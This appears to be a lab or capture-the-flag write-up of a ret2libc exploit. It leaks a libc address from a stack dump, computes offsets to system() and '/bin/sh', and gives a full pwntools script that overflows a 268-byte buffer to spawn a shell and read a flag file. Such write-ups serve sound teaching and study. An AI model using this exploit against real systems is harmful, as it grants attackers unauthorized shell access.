## Description
So we have a check binary, which prints out the addresses of system(), printf(), and stack. we see that though stack moves around relatively, system and printf are always a constant offset between each other. 

The target binary outputs some memory on the stack, which looks like this: 
```c
[0xfff375f8] 0x00000000
[0xfff375fc] 0x00000001
[0xfff37600] 0x00000000
[0xfff37604] 0x00000000
[0xfff37608] 0x00000000
[0xfff3760c] 0xfff37630
[0xfff37610] 0xf7f86e34
[0xfff37614] 0xfff376ec
[0xfff37618] 0x00000000
[0xfff3761c] 0xf7d7acb9      ; this is the 10th line, containing the return address after main.
[0xfff37620] 0x00000000
[0xfff37624] 0xfff376e4
[0xfff37628] 0xf7d9413d
[0xfff3762c] 0xf7d7acb9
[0xfff37630] 0x00000001
[0xfff37634] 0xfff376e
```
0xf7d7acb9 points to “__libc_start_call_main+121”, which is inside libc. We can calculate relative offsets, and use this to navigate to bin_sh, and system function within libc. 

inside pwndbg, i used `search “bin/sh”` to find address of bin/sh string inside libc. subtracting from the return address offset, we get 0x1a012f

similarly, i used `x/i system` to find the address of libc_system. I calculated the following offsets from the address of the leaked value. 
```python
binsh_addr = leaked_addr + 0x1a012f
system_addr = leaked_addr + 0x2b777
```

The exploit strategy will be a return address overwrite and we will return to libc with a pointer to the libc /bin/sh on the stack. I confirmed the overflow using `cyclic 500 | /home/lab05/libbase/target`, and we see we control the eip after a 268 byte payload. 

## Exploit

```
#!/usr/bin/env python3

from pwn import *

# TODO: required amount of input to reach return address?
BUFFER_SIZE = 268

if __name__ == "__main__":
    p = process("/home/lab05/libbase/target")
    ct = -1
    leaked_addr = None
    while True:
        line = p.readlineS().strip()
        ct += 1
        if line == ">":
            break
        else:
            # TODO: collect info from this?
            print(ct, line, end='' if ct == 10 else '\n')
            if ct == 10: 
                leaked_addr = int(line.split()[-1], 16)
                print(f'<<<leaked {leaked_addr}>>>')

    # TODO: calculate addresses of system() and "/bin/sh"?
    system_addr = leaked_addr + 0x2b777
    binsh_addr = leaked_addr + 0x1a012f

    payload = (b"A" * BUFFER_SIZE) + p32(system_addr) + b"BBBB" + p32(binsh_addr)

    p.sendline(payload)
    p.sendline(b"/usr/bin/id")
    p.sendline(b"/bin/cat /proc/flag")
    p.sendline(b"exit")

    p.stream()
```
